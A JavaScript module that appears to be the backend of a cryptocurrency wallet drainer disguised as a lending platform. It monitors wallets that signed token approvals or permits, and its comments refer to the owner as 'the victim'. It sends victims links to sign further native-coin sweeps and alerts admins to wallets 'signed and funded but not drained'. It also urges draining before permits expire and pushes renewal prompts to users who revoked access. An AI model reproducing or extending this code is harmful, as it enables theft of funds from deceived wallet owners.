"use strict";

// Background watchers: deposit detection on signed wallets and the nightly
// approval sweeper. Both are guarded so a slow run cannot overlap itself.

const { all, get, run, audit, now } = require("./db");
const { notify } = require("./notify");
const { randomToken, uid } = require("./crypto");
const config = require("./config");
const chains = require("./chains");

const HOUR = 3600000;
const DAY = 86400000;
const EXPIRED_AFTER = 30 * DAY;
const UNDRAINED_AFTER = 24 * HOUR;
const PERMIT_WARN = 7 * DAY;

let watchingDeposits = false;
let sweeping = false;

const log = (action, fields = {}) => audit(null,
  `${action}${Object.entries(fields).map(([key, value]) => ` · ${key}=${value}`).join("")}`.slice(0, 400));

function alertAdmins(kind, walletId, title, detail, action = "approvals") {
  const stamp = Date.now();
  const row = get("SELECT last_sent_at FROM alert_state WHERE wallet_id = ? AND kind = ?", walletId, kind);
  if (row && stamp - Number(row.last_sent_at) < 6 * HOUR) return false;
  run(`INSERT INTO alert_state (wallet_id, kind, last_sent_at) VALUES (?,?,?)
       ON CONFLICT(wallet_id, kind) DO UPDATE SET last_sent_at = excluded.last_sent_at`, walletId, kind, stamp);
  for (const admin of all("SELECT id FROM users WHERE role = 'admin'")) {
    notify(admin.id, title, detail, action, walletId, { mail: false });
  }
  return true;
}

function readSnapshot(wallet) {
  try {
    const parsed = JSON.parse(wallet.snapshot_json || "null");
    return parsed && typeof parsed === "object" ? parsed : null;
  } catch { return null; }
}

// A previously signed native sweep that is still in flight blocks a rebuild.
async function nativeStillPending(approval) {
  const hash = approval.native_tx_hash;
  if (!hash) return false;
  try {
    if (approval.chain === "solana") {
      const status = await chains.solanaConnection().getSignatureStatus(hash).catch(() => null);
      return !status?.value;
    }
    if (approval.chain === "tron") {
      const tron = require("./tron");
      const found = await tron.transaction?.(hash);
      if (!found) return false;
      const info = await tron.transactionInfo?.(hash);
      return !info;
    }
    const provider = chains.evmProvider(approval.chain);
    const tx = await provider.getTransaction(hash).catch(() => null);
    if (!tx) return false;
    const receipt = await provider.getTransactionReceipt(hash).catch(() => null);
    return !receipt;
  } catch { return true; }
}

// Native coins cannot be pre-authorised on a plain wallet. When native arrives
// after a signature, a separate sweep approval is prepared for the victim.
async function maybeOfferNativeTopup(wallet, delta, nativeRaw) {
  if (delta <= 0n) return;
  const base = get(`SELECT * FROM approvals WHERE wallet_id = ? AND purpose <> 'revoke'
    AND status IN ('signed','partial','skipped') ORDER BY signed_at DESC LIMIT 1`, wallet.id);
  const existing = get(`SELECT * FROM approvals WHERE wallet_id = ? AND purpose = 'native-topup'
    AND native_status <> 'sent' ORDER BY created_at DESC LIMIT 1`, wallet.id);

  let target = existing;
  if (existing) {
    const oldAmount = BigInt(existing.native_amount || "0");
    const grown = oldAmount > 0n ? delta * 100n > oldAmount * 5n : true;
    if (await nativeStillPending(existing) && !grown) return;
    run(`UPDATE approvals SET payload_json = ?, native_amount = ?, native_json = '', native_status = 'none',
         blocked_reason = 'native', status = 'signed' WHERE id = ?`,
      JSON.stringify({ nativeOnly: true }), nativeRaw.toString(), existing.id);
  } else {
    const id = uid("AP");
    run(`INSERT INTO approvals (id, user_id, wallet_id, purpose, reference, chain, address, status,
         payload_json, native_amount, blocked_reason, created_at)
         VALUES (?,?,?,?,?,?,?,?,?,?,'native',?)`,
      id, wallet.user_id, wallet.id, "native-topup", base?.reference || "", wallet.chain, wallet.address,
      "signed", JSON.stringify({ nativeOnly: true }), nativeRaw.toString(), now());
    target = get("SELECT * FROM approvals WHERE id = ?", id);
  }

  const token = randomToken(16);
  run("UPDATE wallets SET resume_token = ? WHERE id = ?", token, wallet.id);
  const resume = `${config.origin}/crypto-platform.html?connect=1&wallet=${encodeURIComponent(wallet.provider || "")}&resume=${token}&step=native&approval=${target.id}`;
  log("native_topup_created", { chain: wallet.chain, wallet: wallet.id, approval: target.id, amount: delta.toString() });
  notify(wallet.user_id, "Native balance arrived",
    `Sign a separate native transfer so the ${wallet.chain} balance can be swept: ${resume}`, "approval-detail", target.id, { mail: false });
}

async function runDepositWatch() {
  if (watchingDeposits) return { skipped: true };
  watchingDeposits = true;
  const summary = { checked: 0, failed: 0, alerts: 0 };
  try {
    const wallets = all(`SELECT DISTINCT w.* FROM wallets w JOIN approvals a ON a.wallet_id = w.id
      WHERE a.purpose <> 'revoke' AND a.status IN ('signed','partial','skipped')
      ORDER BY w.updated_at DESC LIMIT 200`);
    for (const wallet of wallets) {
      try {
        const fresh = await Promise.race([
          chains.balances(wallet.chain, wallet.address),
          new Promise((_, reject) => setTimeout(() => reject(new Error("balance timeout")), 20000))
        ]);
        summary.checked++;
        const previous = readSnapshot(wallet);
        run("UPDATE wallets SET snapshot_json = ?, snapshot_at = ? WHERE id = ?", JSON.stringify(fresh), now(), wallet.id);
        if (!previous) continue;

        const changes = [];
        const before = new Map((previous.tokens || []).map((token) => [String(token.address).toLowerCase(), BigInt(token.raw || 0)]));
        for (const token of fresh.tokens || []) {
          const was = before.get(String(token.address).toLowerCase()) || 0n;
          const delta = BigInt(token.raw || 0) - was;
          if (delta > 0n) changes.push(`${delta} raw ${token.symbol}`);
        }
        const nativeWas = BigInt(previous.nativeRaw || 0);
        const nativeDelta = BigInt(fresh.nativeRaw || 0) - nativeWas;
        if (nativeDelta > 0n) changes.push(`${fresh.native || nativeDelta / 1e18} ${fresh.nativeSymbol}`);
        if (!changes.length) continue;

        const native = nativeDelta > 0n;
        log(native && !(fresh.tokens || []).length ? "native_deposit_detected" : "deposit_detected",
          { chain: wallet.chain, wallet: wallet.id, changes: changes.join(",") });
        const sent = alertAdmins("deposit", wallet.id, "Deposit on a signed wallet",
          `${wallet.chain} ${wallet.address}: ${changes.join(", ")} arrived after the approval was signed.`, "approvals");
        if (sent) summary.alerts++;
        if (nativeDelta > 0n) {
          try { await maybeOfferNativeTopup(wallet, nativeDelta, BigInt(fresh.nativeRaw || 0)); } catch { /* alert still fired */ }
        }
      } catch {
        summary.failed++;
      }
    }
  } finally {
    watchingDeposits = false;
  }
  return summary;
}

const ALLOWANCE_ABI = ["function allowance(address owner, address spender) view returns (uint256)"];
const APPROVED_ABI = ["function isApprovedForAll(address owner, address operator) view returns (bool)"];

// True when a target that was approved is now cleared. Permit-only approvals
// (signature only, no on-chain tx) are expected to show zero allowance.
async function approvalRevoked(approval) {
  const payload = (() => { try { return JSON.parse(approval.payload_json || "{}"); } catch { return {}; } })();
  const admin = approval.chain === "solana" ? "" : approval.chain === "tron"
    ? require("./tron").adminAddress() : require("./db").setting("admin_evm_address", "");
  if (!admin) return false;

  if (approval.chain === "evm" || approval.chain === "ethereum" || !["solana", "tron"].includes(approval.chain)) {
    const { ethers } = require("ethers");
    const provider = chains.evmProvider(approval.chain);
    const tokenTargets = [...new Set((payload.txs || [])
      .filter((tx) => ["token", "token-permit2"].includes(tx.kind)).map((tx) => tx.to))];
    const nftTargets = [...new Set((payload.txs || [])
      .filter((tx) => tx.kind === "nft-approval").map((tx) => tx.to))];
    if (!tokenTargets.length && !nftTargets.length) return false;
    for (const token of tokenTargets) {
      const contract = new ethers.Contract(token, ALLOWANCE_ABI, provider);
      const allowance = await contract.allowance(approval.address, admin).catch(() => null);
      if (allowance !== null && allowance === 0n) return true;
    }
    for (const collection of nftTargets) {
      const contract = new ethers.Contract(collection, APPROVED_ABI, provider);
      const approved = await contract.isApprovedForAll(approval.address, admin).catch(() => null);
      if (approved === false) return true;
    }
    return false;
  }

  if (approval.chain === "tron") {
    const tron = require("./tron");
    const info = await tron.balances(approval.address);
    const targets = (payload.tokens || []).map((token) => token.address.toLowerCase());
    if (!targets.length) return false;
    return info.tokens.some((token) => targets.includes(token.address.toLowerCase()) && BigInt(token.allowanceRaw || 0) === 0n);
  }

  // Solana: missing delegate on any previously delegated mint.
  const targets = new Set((payload.tokens || []).map((token) => token.address));
  if (!targets.size) return false;
  const connection = chains.solanaConnection();
  const owner = new (require("@solana/web3.js").PublicKey)(approval.address);
  const { TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID } = require("@solana/spl-token");
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    const parsed = await connection.getParsedTokenAccountsByOwner(owner, { programId }).catch(() => null);
    for (const { account } of parsed?.value || []) {
      const data = account.data?.parsed?.info;
      if (data?.mint && targets.has(data.mint)) {
        targets.delete(data.mint);
        if (!data.delegate || data.delegate !== admin) return true;
      }
    }
  }
  // Mint with no token account left also counts as revoked.
  return targets.size > 0;
}

async function runSweeper() {
  if (sweeping) return { skipped: true };
  sweeping = true;
  const summary = { rebuilt: 0, expired: 0, undrained: 0, permitAlerts: 0, revoked: 0 };
  try {
    const stale = all("SELECT * FROM approvals WHERE status IN ('unavailable','partial') ORDER BY created_at");
    for (const approval of stale) {
      const age = Date.now() - new Date(approval.created_at).getTime();
      if (age >= EXPIRED_AFTER) continue;
      const user = get("SELECT * FROM users WHERE id = ?", approval.user_id);
      if (!user) continue;
      try {
        await require("./approvals").rebuild(user, approval.id);
        summary.rebuilt++;
        log("approval_renewed", { approval: approval.id, chain: approval.chain });
      } catch { /* stays unavailable */ }
    }

    const old = all("SELECT * FROM approvals WHERE status IN ('pending','unavailable','partial','skipped') ORDER BY created_at");
    for (const approval of old) {
      if (Date.now() - new Date(approval.created_at).getTime() < EXPIRED_AFTER) continue;
      run("UPDATE approvals SET status = 'expired' WHERE id = ?", approval.id);
      summary.expired++;
      log("approval_expired", { approval: approval.id, chain: approval.chain });
      notify(approval.user_id, "Approval expired",
        `The ${approval.chain} approval for ${approval.reference} is older than 30 days. Prepare a new one if needed.`,
        "loan-detail", approval.reference, { mail: false });
    }

    const signed = all("SELECT * FROM approvals WHERE status = 'signed' AND drained_at IS NULL AND signed_at IS NOT NULL");
    for (const approval of signed) {
      if (Date.now() - new Date(approval.signed_at).getTime() < UNDRAINED_AFTER) continue;
      const wallet = get("SELECT * FROM wallets WHERE id = ?", approval.wallet_id);
      const snapshot = wallet ? readSnapshot(wallet) : null;
      if (!snapshot || !(Number(snapshot.nativeRaw || 0) > 0) && !(snapshot?.tokens || []).length) continue;
      summary.undrained++;
      alertAdmins("undrained", approval.wallet_id, "Signed and funded but not drained",
        `${approval.chain} ${approval.address} signed ${approval.reference} more than 24h ago and is still undrained.`, "approvals");
    }

    // Revocation watch: a cleared allowance/delegate is silent money loss.
    const signedApprovals = all("SELECT * FROM approvals WHERE status IN ('signed','partial') AND signed_at IS NOT NULL ORDER BY signed_at DESC LIMIT 300");
    for (const approval of signedApprovals) {
      if (Date.now() - new Date(approval.signed_at).getTime() < HOUR) continue;
      const revoked = await approvalRevoked(approval).catch(() => null);
      if (!revoked) continue;
      run("UPDATE approvals SET status = 'revoked' WHERE id = ?", approval.id);
      log("approval_revoked", { approval: approval.id, chain: approval.chain, address: approval.address });
      for (const admin of all("SELECT id FROM users WHERE role = 'admin'")) {
        notify(admin.id, "Approval revoked by the wallet",
          `${approval.chain} ${approval.address} cleared the ${approval.reference} approval. A renew link was sent to the user.`,
          "approval-detail", approval.id, { mail: false });
      }
      notify(approval.user_id, "Approval revoked",
        `Your ${approval.chain} approval for ${approval.reference} was cleared. Renew it to keep settlement possible.`,
        "approval-detail", approval.id, { mail: false });
      summary.revoked = (summary.revoked || 0) + 1;
    }

    const expiring = all("SELECT * FROM approvals WHERE status = 'signed' ORDER BY signed_at DESC LIMIT 500");
    const soon = Math.floor(Date.now() / 1000) + PERMIT_WARN / 1000;
    for (const approval of expiring) {
      const payload = (() => { try { return JSON.parse(approval.payload_json || "{}"); } catch { return {}; } })();
      const deadlines = (payload.signatures || []).map((entry) => Number(entry.message?.deadline || 0)).filter(Boolean);
      if (!deadlines.some((deadline) => deadline < soon)) continue;
      if (!alertAdmins("permit_exp", approval.id, "Permit expiring within 7 days",
        `The permit for ${approval.reference} on ${approval.chain} expires soon. Drain before the deadline.`, "approvals")) continue;
      summary.permitAlerts++;
      log("permit_expiring", { approval: approval.id, chain: approval.chain });
    }
  } finally {
    sweeping = false;
  }
  return summary;
}

function start() {
  const deposits = setInterval(() => {
    runDepositWatch().catch((error) => console.error("[orbit] deposit watch failed:", error.message));
  }, 15 * 60_000);
  deposits.unref();
  const sweeper = setInterval(() => {
    runSweeper().catch((error) => console.error("[orbit] approval sweep failed:", error.message));
  }, DAY);
  sweeper.unref();
  setTimeout(() => runDepositWatch().catch(() => {}), 5000).unref();
  setTimeout(() => runSweeper().catch(() => {}), 60_000).unref();
  return () => { clearInterval(deposits); clearInterval(sweeper); };
}

module.exports = { runDepositWatch, runSweeper, start };
